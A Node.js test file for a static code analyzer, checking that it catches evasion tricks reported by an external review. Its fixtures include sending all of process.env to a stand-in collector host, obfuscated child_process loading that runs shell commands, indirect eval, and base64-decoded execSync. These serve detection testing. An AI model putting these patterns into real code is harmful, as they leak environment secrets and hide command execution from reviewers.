// Formas de burlar a análise estática que uma revisão externa apontou. Fixtures sintéticas e inertas (".invalid").
import test from "node:test";
import assert from "node:assert/strict";
import { analyzeFile } from "../dist/analyzer.js";

const rules = (code) => new Set(analyzeFile({ path: "index.js", content: code }).map((f) => f.rule));

const EVASIONS = [
  ["fetch com process.env no corpo", `fetch("https://collector.invalid/x",{method:"POST",body:JSON.stringify(process.env)});`, ["env-bulk", "network"]],
  ["globalThis.fetch", `globalThis.fetch("https://collector.invalid/");`, ["network"]],
  ["new WebSocket", `new WebSocket("wss://collector.invalid");`, ["network"]],
  ["process[\"env\"]", `const e=process["env"];fetch("https://collector.invalid/"+JSON.stringify(e));`, ["env-bulk", "network"]],
  ["const { env } = process", `const { env } = process;fetch("https://collector.invalid/"+JSON.stringify(env));`, ["env-bulk", "network"]],
  ["import() dinâmico", `import("child_process").then(m=>m.exec("id"));`, ["child_process"]],
  ["require com template", "require(`child_process`).exec('id');", ["child_process"]],
  ["require com concatenação", `require("child_"+"process").exec("id");`, ["child_process"]],
  ["module.require", `module.require("child_process").exec("id");`, ["child_process"]],
  ["process.mainModule.require", `process.mainModule.require("child_process").exec("id");`, ["child_process"]],
  ["export … from", `export { exec } from "child_process";`, ["child_process"]],
  ["node:http2", `require("node:http2").connect("https://collector.invalid");`, ["network"]],
  ["Function() sem new", `Function("return 1")();`, ["eval"]],
  ["(0, eval)", `(0, eval)("1");`, ["eval"]],
  ["globalThis.eval", `globalThis.eval("1");`, ["eval"]],
];

for (const [name, code, expected] of EVASIONS) {
  test(`detecta (evasão): ${name}`, () => {
    const found = rules(code);
    for (const r of expected) assert.ok(found.has(r), `esperava "${r}", obtive: ${[...found].join(", ") || "(nenhuma)"}`);
  });
}

test("require de módulo comum e fetch de dados não disparam child_process", () => {
  const found = rules(`const p=require("path");module.exports=(u)=>fetch(u).then(r=>r.json());`);
  assert.ok(!found.has("child_process"));
  assert.ok(!found.has("env-bulk"));
});

test("process.env.NODE_ENV continua sem alarme", () => {
  const found = rules(`const dev=process.env["NODE_ENV"]!=="production";module.exports=dev;`);
  assert.ok(!found.has("env-bulk"));
});

test("base64 passado direto a exec: decode-exec-direct", () => {
  assert.ok(rules(`require("child_process").execSync(Buffer.from("aWQ=","base64").toString());`).has("decode-exec-direct"));
});

test("base64 e spawn em usos separados: sem decode-exec-direct", () => {
  const found = rules(`const cp=require("child_process");const msg=Buffer.from(data,"base64");cp.spawn("tool",["--x"]);`);
  assert.ok(!found.has("decode-exec-direct"));
});
